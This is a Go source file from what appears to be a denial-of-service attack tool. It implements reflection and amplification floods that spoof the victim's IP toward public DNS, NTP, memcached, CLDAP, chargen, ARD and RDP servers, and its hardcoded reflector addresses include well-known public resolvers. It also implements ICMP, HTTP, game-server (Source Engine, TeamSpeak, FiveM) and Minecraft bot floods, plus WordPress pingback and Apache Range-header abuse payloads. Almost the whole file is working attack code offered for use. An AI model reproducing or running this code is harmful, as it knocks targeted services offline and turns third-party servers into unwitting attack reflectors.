package main

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"math/rand"
	"net"
	"strings"
	"sync/atomic"
	"syscall"
	"time"
)

var ampModes = map[string]struct {
	port int
	seed []string
	mk   func(*rand.Rand) []byte
}{
	"dns": {53, []string{"8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9",
		"149.112.112.112", "208.67.222.222", "208.67.220.220", "64.6.64.6", "77.88.8.8"},
		func(rnd *rand.Rand) []byte {
			b := []byte("\x45\x67\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01\x02\x73\x6c\x00\x00\xff\x00\x01\x00\x00\x29\xff\xff\x00\x00\x00\x00\x00\x00")
			b[0], b[1] = byte(rnd.Intn(256)), byte(rnd.Intn(256))
			return b
		}},
	"ntp": {123, []string{"216.239.35.0", "216.239.35.4", "162.159.200.1", "162.159.200.123", "17.253.84.125"},
		func(*rand.Rand) []byte { return []byte("\x17\x00\x03\x2a\x00\x00\x00\x00") }},
	"mem": {11211, []string{"1.1.1.1", "45.33.1.1", "104.236.246.21"},
		func(*rand.Rand) []byte { return []byte("\x00\x01\x00\x00\x00\x01\x00\x00gets p h e\n") }},
	"cldap": {389, []string{"1.1.1.1", "198.51.44.1", "213.154.228.4"},
		func(*rand.Rand) []byte {
			return []byte("\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\x87\x0b\x6f\x62\x6a\x65\x63\x74\x63\x6c\x61\x73\x73\x30\x00")
		}},
	"char": {19, []string{"104.131.107.26", "198.50.240.174"},
		func(*rand.Rand) []byte { return []byte("\x01") }},
	"ard": {3283, []string{"17.253.84.125"},
		func(*rand.Rand) []byte { return []byte("\x00\x14\x00\x00") }},
	"rdp": {3389, []string{"17.253.84.125"},
		func(*rand.Rand) []byte { return []byte("\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00") }},
}

var tor2web = []string{"onion.city", "onion.cab", "onion.direct", "onion.sh", "onion.link",
	"onion.ws", "onion.pet", "onion.rip", "onion.plus", "onion.top", "tor2web.org", "tor2web.fi"}

func originOf(u string) string {
	i := strings.Index(u, "://")
	if i < 0 {
		return u
	}
	if k := strings.IndexAny(u[i+3:], "/?#"); k >= 0 {
		return u[:i+3+k]
	}
	return u
}

func randBytes(rnd *rand.Rand, n int) []byte {
	b := make([]byte, n)
	rnd.Read(b)
	return b
}

func torURL(u string, rnd *rand.Rand) string {
	g := tor2web[rnd.Intn(len(tor2web))]
	i := strings.Index(u, "://")
	if i < 0 {
		return u
	}
	rest := u[i+3:]
	if k := strings.IndexAny(rest, "/?#"); k >= 0 {
		return u[:i+3] + rest[:k] + "." + g + rest[k:]
	}
	return u[:i+3] + rest + "." + g
}

func xmlrpc(rnd *rand.Rand) string {
	return `<?xml version='1.0' encoding='iso-8859-1'?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>` +
		token(rnd, 64) + `</string></value></param><param><value><string>` + token(rnd, 64) +
		`</string></value></param></params></methodCall>`
}

func apacheRange() string {
	var sb strings.Builder
	sb.WriteString("bytes=0-")
	for i := 1; i < 1024; i++ {
		fmt.Fprintf(&sb, ",5-%d", i)
	}
	return sb.String()
}

func rawUDPInit(r *Runner) {
	lc := net.ListenConfig{Control: func(_, _ string, c syscall.RawConn) error {
		var serr error
		if err := c.Control(func(fd uintptr) {
			serr = syscall.SetsockoptInt(int(fd), syscall.IPPROTO_IP, syscall.IP_HDRINCL, 1)
		}); err != nil {
			return err
		}
		return serr
	}}
	s, err := lc.ListenPacket(r.ctx, "ip4:udp", "0.0.0.0")
	if err != nil {
		r.Log("raw socket needs root: %v", err)
		return
	}
	r.rawUDP = s
	if ips, err := net.LookupIP(r.host()); err == nil {
		for _, ip := range ips {
			if v4 := ip.To4(); v4 != nil {
				r.ampDst = v4
				break
			}
		}
	}
	if r.ampDst == nil {
		r.Log("cannot resolve %s", r.host())
	}
}

func ampInit(key string) func(*Runner) {
	return func(r *Runner) {
		d := ampModes[key]
		r.ampPort = d.port
		r.ampMake = d.mk
		if len(r.job.Servers) == 0 {
			r.job.Servers = append(r.job.Servers, d.seed...)
		}
		rawUDPInit(r)
	}
}

func randSrc(rnd *rand.Rand) net.IP {
	return net.IPv4(byte(rnd.Intn(223)+1), byte(rnd.Intn(256)), byte(rnd.Intn(256)), byte(rnd.Intn(254)+1)).To4()
}

func ipHdr(src, dst net.IP, proto byte, total int) []byte {
	ip := make([]byte, 20)
	ip[0] = 0x45
	binary.BigEndian.PutUint16(ip[2:], uint16(total))
	binary.BigEndian.PutUint16(ip[6:], 0x4000)
	ip[8] = 64
	ip[9] = proto
	copy(ip[12:], src)
	copy(ip[16:], dst)
	binary.BigEndian.PutUint16(ip[10:], cksum(ip))
	return ip
}

func buildIPUDP(src, dst net.IP, sport, dport int, payload []byte) []byte {
	udp := make([]byte, 8+len(payload))
	binary.BigEndian.PutUint16(udp[0:], uint16(sport))
	binary.BigEndian.PutUint16(udp[2:], uint16(dport))
	binary.BigEndian.PutUint16(udp[4:], uint16(len(udp)))
	copy(udp[8:], payload)
	ln := len(udp)
	pseudo := append(append(append([]byte{}, src...), dst...), 0, 17, byte(ln>>8), byte(ln))
	binary.BigEndian.PutUint16(udp[6:], cksum(append(pseudo, udp...)))
	return append(ipHdr(src, dst, 17, 20+len(udp)), udp...)
}

func (r *Runner) fire(pkt []byte, dst net.IP) {
	r.bw.waitN(r.ctx, float64(len(pkt)))
	if _, err := r.rawUDP.WriteTo(pkt, &net.IPAddr{IP: dst}); err == nil {
		atomic.AddUint64(&r.st.sent, 1)
		atomic.AddUint64(&r.st.bytes, uint64(len(pkt)))
	} else {
		atomic.AddUint64(&r.st.errs, 1)
	}
}

func runAmp(r *Runner, rnd *rand.Rand) {
	if r.rawUDP == nil || r.ampDst == nil || len(r.job.Servers) == 0 {
		return
	}
	srv := r.job.Servers[rnd.Intn(len(r.job.Servers))]
	host, port := srv, r.ampPort
	if h, p, err := net.SplitHostPort(srv); err == nil {
		host = h
		fmt.Sscanf(p, "%d", &port)
	}
	dip := net.ParseIP(host).To4()
	if dip == nil {
		return
	}
	r.fire(buildIPUDP(r.ampDst, dip, r.ampPort, port, r.ampMake(rnd)), dip)
}

func runICMP(r *Runner, rnd *rand.Rand) {
	if r.rawUDP == nil || r.ampDst == nil {
		return
	}
	n := rnd.Intn(1008) + 16
	icmp := make([]byte, 8+n)
	icmp[0] = 8
	binary.BigEndian.PutUint16(icmp[4:], uint16(rnd.Intn(65535)))
	binary.BigEndian.PutUint16(icmp[6:], uint16(rnd.Intn(65535)))
	for i := 8; i < len(icmp); i++ {
		icmp[i] = 'A'
	}
	binary.BigEndian.PutUint16(icmp[2:], cksum(icmp))
	src := randSrc(rnd)
	r.fire(append(ipHdr(src, r.ampDst, 1, 20+len(icmp)), icmp...), r.ampDst)
}

func runPPS(r *Runner, rnd *rand.Rand) {
	c, ok := r.rawConn()
	if !ok {
		return
	}
	defer c.Close()
	req := "GET /" + token(rnd, 6) + " HTTP/1.1\r\nHost: " + r.hostHdr() + "\r\n\r\n"
	if _, err := c.Write([]byte(req)); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	atomic.AddUint64(&r.st.bytes, uint64(len(req)))
	atomic.AddUint64(&r.st.ok, 1)
}

func runVSE(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("udp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	pkt := []byte("\xff\xff\xff\xffTSource Engine Query\x00")
	if _, err := c.Write(pkt); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
}

func runTS3(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("udp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	if _, err := c.Write([]byte("\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02")); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
}

func runFivem(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("udp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	if _, err := c.Write([]byte("\xff\xff\xff\xffgetinfo xxx\x00\x00\x00")); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
}

func runFivemToken(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("udp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Timeout))
	h := randBytes(rnd, 16)
	h[6] = h[6]&0x0f | 0x40
	h[8] = h[8]&0x3f | 0x80
	tok := fmt.Sprintf("token=%x-%x-%x-%x-%x&guid=%d",
		h[0:4], h[4:6], h[6:8], h[8:10], h[10:16], 76561197960265728+rnd.Int63n(40000000000))
	if _, err := c.Write([]byte(tok)); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
}

func mcHandshakeState(host string, port int, state int32) []byte {
	var p []byte
	p = putVarInt(p, 0)
	p = putVarInt(p, 47)
	p = putVarInt(p, int32(len(host)))
	p = append(p, host...)
	p = append(p, byte(port>>8), byte(port))
	p = putVarInt(p, state)
	out := putVarInt(nil, int32(len(p)))
	return append(append(out, p...), 0x01, 0x00)
}

func mcPacket(id int32, data []byte) []byte {
	body := putVarInt(nil, id)
	body = append(body, data...)
	return append(putVarInt(nil, int32(len(body))), body...)
}

func mcStr(s string) []byte {
	return append(putVarInt(nil, int32(len(s))), s...)
}

func runMcBOT(r *Runner, rnd *rand.Rand) {
	c, err := net.DialTimeout("tcp", r.addr(), r.job.Timeout)
	if err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(r.job.Hold + 5*time.Second))
	hs := mcHandshakeState(r.hostHdr(), r.job.Port, 2)
	if _, err := c.Write(hs); err != nil {
		atomic.AddUint64(&r.st.errs, 1)
		return
	}
	c.Write(mcPacket(0x00, mcStr("MHD_"+token(rnd, 5))))
	atomic.AddUint64(&r.st.sent, 1)
	atomic.AddUint64(&r.st.ok, 1)
	for r.ctx.Err() == nil {
		if !r.pause(1100 * time.Millisecond) {
			return
		}
		if _, err := c.Write(mcPacket(0x01, mcStr("/login "+token(rnd, 6)))); err != nil {
			return
		}
		atomic.AddUint64(&r.st.bytes, 24)
	}
}
